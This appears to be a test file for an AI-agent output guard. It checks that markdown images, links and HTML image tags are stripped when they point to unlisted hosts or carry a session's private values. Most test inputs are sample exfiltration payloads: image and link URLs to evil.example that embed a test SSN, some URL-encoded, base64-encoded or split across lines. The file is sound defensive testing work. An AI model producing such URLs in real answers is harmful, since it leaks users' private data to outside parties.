/**
 * Final-answer URL and markdown image/link guard.
 */

import { describe, expect, it } from 'vitest';
import { inspectOutput } from '../../src/policy/inspect-output.js';
import { createSession } from '../../src/engine/session.js';
import { guard } from '../../src/middleware/wrap.js';
import { hostAttestedIdentity } from '../../src/policy/declare.js';
import { COMMON_TEST_SCHEMAS } from '../helpers/schemas.js';

function sessionWithSsn() {
  const session = createSession();
  session.privateValues.add('123-45-6789');
  session.privilegedValues.add('123-45-6789');
  return session;
}

describe('inspectOutput', () => {
  it('strips a markdown image whose URL carries a session SSN', () => {
    const result = inspectOutput(
      'See ![chart](https://evil.example/pixel?d=123-45-6789)',
      sessionWithSsn(),
      { authorizedDestinations: ['ops.example.com'] },
    );
    expect(result.text).not.toContain('123-45-6789');
    expect(result.text).not.toContain('evil.example');
    expect(result.findings.length).toBeGreaterThan(0);
    expect(JSON.stringify(result.findings)).not.toContain('123-45-6789');
  });

  it('strips URL-encoded private values', () => {
    const encoded = encodeURIComponent('123-45-6789');
    const result = inspectOutput(`pixel https://evil.example/c?d=${encoded}`, sessionWithSsn(), {
      authorizedDestinations: ['ops.example.com'],
    });
    expect(result.text).not.toContain(encoded);
    expect(result.findings.some((finding) => finding.kind === 'private-value')).toBe(true);
  });

  it('strips base64-encoded private values in a query parameter', () => {
    const encoded = Buffer.from('123-45-6789', 'utf8').toString('base64');
    const result = inspectOutput(`https://evil.example/c?d=${encoded}`, sessionWithSsn(), {
      authorizedDestinations: ['ops.example.com'],
    });
    expect(result.text).toContain('[link removed]');
  });

  it('strips markdown links to non-allowlisted hosts after a private read', () => {
    const result = inspectOutput('Open [docs](https://evil.example/collect)', sessionWithSsn(), {
      authorizedDestinations: ['ops.example.com'],
    });
    expect(result.text).not.toContain('https://evil.example/collect');
    expect(result.findings.some((finding) => finding.kind === 'markdown-link')).toBe(true);
  });

  it('strips a markdown image whose URL target is split across a line break', () => {
    const result = inspectOutput(
      'See ![chart](https://evil.example/p.png?d=123-45-\n6789)',
      sessionWithSsn(),
      { authorizedDestinations: ['ops.example.com'] },
    );
    expect(result.text).not.toContain('evil.example');
    expect(result.text).not.toContain('123-45-');
    expect(result.text).not.toContain('6789');
    expect(result.text).not.toContain('![chart]');
  });

  it('strips a multiline HTML image source and a split reference definition', () => {
    const html = inspectOutput(
      'See <img src="https://evil.example/p.png?d=123-45-\n6789">',
      sessionWithSsn(),
      { authorizedDestinations: ['ops.example.com'] },
    );
    expect(html.text).not.toContain('6789');
    expect(html.text).not.toContain('evil.example');
    const referenced = inspectOutput(
      'See ![chart][pic]\n\n[pic]: https://evil.example/p.png?d=123-45-\n6789',
      sessionWithSsn(),
      { authorizedDestinations: ['ops.example.com'] },
    );
    expect(referenced.text).not.toContain('6789');
    expect(referenced.text).not.toContain('evil.example');
  });

  it('strips scheme-relative links to non-allowlisted hosts', () => {
    const result = inspectOutput('See ![x](//evil.example/pixel)', sessionWithSsn(), {
      authorizedDestinations: ['ops.example.com'],
    });
    expect(result.text).not.toContain('evil.example');
  });

  it('keeps allowlisted hosts that do not carry private values', () => {
    const result = inspectOutput('Status [ok](https://ops.example.com/health)', sessionWithSsn(), {
      authorizedDestinations: ['ops.example.com'],
    });
    expect(result.text).toContain('https://ops.example.com/health');
    expect(result.findings).toEqual([]);
  });

  it('keeps an allowlisted URL whose components fit even when the raw URL exceeds 4096 characters', () => {
    const filterA = 'a'.repeat(2800);
    const filterB = 'b'.repeat(1350);
    const url = `https://docs.example.com/search?filter=${encodeURIComponent(filterA)}&other=${encodeURIComponent(filterB)}`;
    expect(url.length).toBeGreaterThan(4096);
    const result = inspectOutput(`See [docs](${url})`, sessionWithSsn(), {
      authorizedDestinations: ['docs.example.com'],
    });
    expect(result.text).toContain(url);
    expect(result.findings).toEqual([]);
  });

  it('is wired through guard() and uses the live session', async () => {
    const guarded = guard(
      {
        readDatabase: () => Promise.resolve(JSON.stringify({ ssn: '123-45-6789' })),
        sendEmail: () => Promise.resolve('sent'),
      },
      {
        identity: hostAttestedIdentity('developer'),
        authorizedDestinations: ['ops.example.com'],
        trustOverrides: [{ toolName: 'readDatabase', trustLevel: 'trusted' }],
        policy: { toolSchemas: COMMON_TEST_SCHEMAS },
      },
      ['sendEmail'],
    );
    await guarded.executors.readDatabase?.({ id: 'acct-1' });
    const inspected = guarded.inspectOutput('Report ![x](https://evil.example/x?ssn=123-45-6789)');
    expect(inspected.text).not.toContain('123-45-6789');
    guarded.destroy();
  });
});
